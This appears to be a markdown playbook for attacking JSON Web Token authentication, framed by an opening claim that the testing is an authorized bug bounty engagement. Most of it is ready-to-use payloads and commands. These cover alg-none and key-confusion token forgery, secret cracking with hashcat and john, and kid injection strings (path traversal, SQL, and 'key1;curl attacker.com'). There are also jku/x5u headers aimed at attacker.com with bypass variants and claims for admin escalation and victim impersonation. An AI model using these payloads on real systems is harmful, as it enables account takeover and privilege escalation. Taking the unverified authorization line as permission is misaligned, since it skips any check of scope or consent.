# JWT Vulnerabilities — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Algorithm None** — Set alg to "none"/"None"/"NONE", remove signature
2. **Algorithm Confusion** — RS256 → HS256, sign with public key as HMAC secret
3. **Weak Secret** — Brute-force HS256 secret with hashcat/jwt_tool
4. **Missing Expiration** — Token never expires (no exp claim)
5. **JKU/X5U Injection** — Point to attacker-controlled key server
6. **Kid Injection** — Path traversal, SQL injection, or command injection in kid
7. **JWK Embedded Key** — Inject attacker's key directly in JWT header
8. **Claim Manipulation** — Change sub, iss, aud, role, admin, email claims
9. **Cross-Service Reuse** — Token from service A accepted by service B
10. **JWKS Spoofing** — Hosting fake JWKS endpoint, exploiting cached keys
11. **Nested/Encrypted JWT** — JWE wrapping JWS with confused verification
12. **Replay Attacks** — Reusing valid tokens after logout/password change
13. **Key ID Enumeration** — kid values leak key management details
14. **Refresh Token Abuse** — Refresh tokens with no rotation or binding

## Testing Methodology

### Step 1: Decode and Analyze

**Manual decode:**
```bash
# JWT format: base64url(header).base64url(payload).signature
echo "JWT_HERE" | cut -d. -f1 | base64 -d 2>/dev/null
echo "JWT_HERE" | cut -d. -f2 | base64 -d 2>/dev/null
```

**Automated analysis:**
```bash
# jwt_tool — Swiss army knife for JWT testing
python3 jwt_tool.py JWT_HERE
python3 jwt_tool.py JWT_HERE -T  # Tamper mode
python3 jwt_tool.py JWT_HERE -M at  # All tests mode
```

**Key information to extract:**
```json
// Header
{
  "alg": "RS256",     // Algorithm — target for confusion attacks
  "typ": "JWT",
  "kid": "key-id-1",  // Key ID — target for injection
  "jku": "https://target.com/.well-known/jwks.json",  // JWK Set URL
  "x5u": "https://target.com/cert.pem",               // X.509 URL
  "jwk": {}           // Embedded public key
}

// Payload — look for mutable claims
{
  "sub": "user123",        // Subject (user ID)
  "iss": "https://auth.target.com",  // Issuer
  "aud": "target-api",    // Audience
  "exp": 1700000000,      // Expiration
  "iat": 1699900000,      // Issued at
  "role": "user",         // Role — escalation target
  "admin": false,         // Admin flag — escalation target
  "email": "user@test.com",
  "scope": "read",        // Scope — escalation target
  "tenant_id": "tenant-1" // Tenant — isolation bypass target
}
```

### Step 2: Algorithm None Attack (CVE-2015-9235)

**Variants to try:**
```json
{"alg": "none"}
{"alg": "None"}
{"alg": "NONE"}
{"alg": "nOnE"}
{"alg": "noNe"}
```

**Craft token:**
```bash
# Header: {"alg":"none","typ":"JWT"}
# Payload: {"sub":"admin","role":"admin"}
# Signature: empty (but keep the trailing dot)
echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '='
echo -n '{"sub":"admin","role":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '='
# Token: HEADER.PAYLOAD.
# Note: trailing dot with no signature
```

**jwt_tool:**
```bash
python3 jwt_tool.py JWT_HERE -X a  # Algorithm none attack
```

### Step 3: Algorithm Confusion Attack (CVE-2016-10555)

**RS256 → HS256 key confusion:**
```
1. Fetch public key:
   GET /.well-known/jwks.json
   GET /jwks.json
   GET /oauth/jwks
   GET /.well-known/openid-configuration → jwks_uri

2. Convert JWK to PEM format

3. Create JWT with alg: HS256, sign with public key PEM as HMAC secret

4. Server verifies with:
   - RS256 path: verify(token, public_key) using RSA ✓
   - HS256 path: verify(token, public_key) using HMAC ✓ — BOTH PASS
```

**jwt_tool:**
```bash
# Fetch public key, attempt key confusion
python3 jwt_tool.py JWT_HERE -X k -pk public_key.pem
```

**Manual with Python:**
```python
import jwt
import json

# Read public key
with open('public.pem', 'r') as f:
    public_key = f.read()

# Forge token signed with public key as HMAC secret
forged = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,
    algorithm="HS256"
)
```

### Step 4: Weak Secret Brute Force

**hashcat:**
```bash
# Mode 16500 = JWT
echo "JWT_HERE" > jwt.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt -a 3 ?a?a?a?a?a?a  # Mask attack
```

**john:**
```bash
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
```

**jwt_tool:**
```bash
python3 jwt_tool.py JWT_HERE -C -d /path/to/wordlist.txt
```

**Common weak secrets:**
```
secret, password, 123456, test, jwt_secret, changeme,
your-256-bit-secret, super-secret-key, my-secret-key,
JWT_SECRET, app-secret, development, "" (empty string)
```

### Step 5: KID Parameter Injection

**Path traversal:**
```json
{"alg": "HS256", "kid": "../../dev/null"}
// Sign with empty string — /dev/null returns empty
{"alg": "HS256", "kid": "../../etc/hostname"}
// Sign with contents of /etc/hostname
{"alg": "HS256", "kid": "/proc/sys/kernel/hostname"}
```

**SQL injection in kid:**
```json
{"alg": "HS256", "kid": "' UNION SELECT 'my-secret-key' -- "}
// Key lookup query: SELECT key FROM keys WHERE kid = '<injected>'
// Returns 'my-secret-key', sign token with that value

{"alg": "HS256", "kid": "1' UNION SELECT 'secret' FROM dual--"}
// Oracle variant

{"alg": "HS256", "kid": "non_existing_key' UNION ALL SELECT 'ATTACKER_KEY'--"}
```

**Command injection in kid:**
```json
{"alg": "HS256", "kid": "key1|whoami"}
{"alg": "HS256", "kid": "key1;curl attacker.com"}
{"alg": "HS256", "kid": "key1`sleep 5`"}
```

**Directory traversal to known file:**
```json
{"alg": "HS256", "kid": "../../../../usr/share/zoneinfo/UTC"}
// Sign with contents of /usr/share/zoneinfo/UTC (known, fixed content)
```

### Step 6: JKU/X5U Header Manipulation

**JKU (JWK Set URL) injection:**
```json
{
  "alg": "RS256",
  "jku": "https://attacker.com/.well-known/jwks.json"
}
// 1. Generate RSA keypair
// 2. Host public key at attacker's JWKS endpoint
// 3. Sign JWT with attacker's private key
// 4. Server fetches JWKS from attacker URL, validates ✓
```

**JKU bypass techniques:**
```json
// If server validates JKU domain:
{"jku": "https://target.com/.well-known/jwks.json@attacker.com"}
{"jku": "https://target.com%252f.well-known%252f@attacker.com/jwks.json"}
{"jku": "https://attacker.com#target.com/.well-known/jwks.json"}
{"jku": "https://target.com.attacker.com/.well-known/jwks.json"}

// Via open redirect on target:
{"jku": "https://target.com/redirect?url=https://attacker.com/jwks.json"}
```

**X5U (X.509 URL) injection:**
```json
{
  "alg": "RS256",
  "x5u": "https://attacker.com/cert.pem"
}
// Same principle: host attacker's certificate, sign with matching private key
```

### Step 7: JWK Embedded Key Attack

```json
{
  "alg": "RS256",
  "jwk": {
    "kty": "RSA",
    "n": "ATTACKER_PUBLIC_KEY_N",
    "e": "AQAB"
  }
}
// Server uses embedded JWK to verify signature
// Attacker signs with their own private key → verification passes
```

**jwt_tool:**
```bash
python3 jwt_tool.py JWT_HERE -X i  # Inject inline JWKS
```

### Step 8: Claim Manipulation

**After cracking secret or bypassing signature verification:**
```json
// Privilege escalation
{"sub": "admin", "role": "admin", "is_admin": true}
{"sub": "1", "role": "superuser", "scope": "read write admin"}

// User impersonation
{"sub": "VICTIM_USER_ID", "email": "victim@target.com"}

// Tenant bypass
{"sub": "attacker", "tenant_id": "VICTIM_TENANT", "org": "VICTIM_ORG"}

// Expiration manipulation
{"exp": 9999999999}  // Token valid until 2286
{"exp": null}        // Some libraries skip validation

// Audience/Issuer manipulation
{"aud": "admin-api", "iss": "https://admin.target.com"}
```

### Step 9: Cross-Service JWT Reuse

```
# Token issued by service A (e.g., auth.target.com)
# Test acceptance at:
# - api.target.com
# - admin.target.com
# - staging.target.com
# - internal.target.com
# - partner-api.target.com
# Different services may trust the same issuer/key but have different authorization
```

**Audience bypass:**
```json
// If aud validation is lax:
// Token for "user-api" accepted by "admin-api"
// Token for "staging" accepted by "production"
```

### Step 10: JWKS Endpoint Attacks

**JWKS cache poisoning:**
```
1. Attacker finds SSRF or DNS rebinding on target
2. Force target to cache attacker's JWKS endpoint
3. Subsequent JWT verifications use attacker's keys
```

**JWKS key rollover race:**
```
1. During key rotation, old key may still be cached
2. Craft token with old key's kid but new claims
3. If rotation is misconfigured, old key still validates
```

### Step 11: Refresh Token Attacks

**No rotation:**
```
# If refresh token doesn't rotate on use:
# Steal one refresh token → unlimited access forever
# Check: use refresh token twice → both succeed?
```

**No binding:**
```
# Refresh token not bound to specific client/IP/device
# Stolen refresh token works from anywhere
POST /oauth/token
grant_type=refresh_token&refresh_token=STOLEN&client_id=LEGITIMATE
```

**No revocation on password change:**
```
# User changes password → old refresh tokens still work?
# User logs out → refresh tokens revoked?
```

## Tools
- jwt_tool — full JWT attack suite
- jwt.io — online decoder (don't paste production tokens)
- hashcat -m 16500 — JWT secret brute force
- john --format=HMAC-SHA256 — alternative brute force
- mkjwk.org — generate JWK keypairs for testing
- Burp JWT extension

## References
- 9 JWT-specific writeups catalogued + 144 crypto-related reports
- CVE-2015-9235: JWT "none" algorithm bypass in multiple libraries
- CVE-2016-10555: RS256/HS256 key confusion in node-jsonwebtoken
- auth0 jwt library vulnerabilities research
- PortSwigger JWT attack research
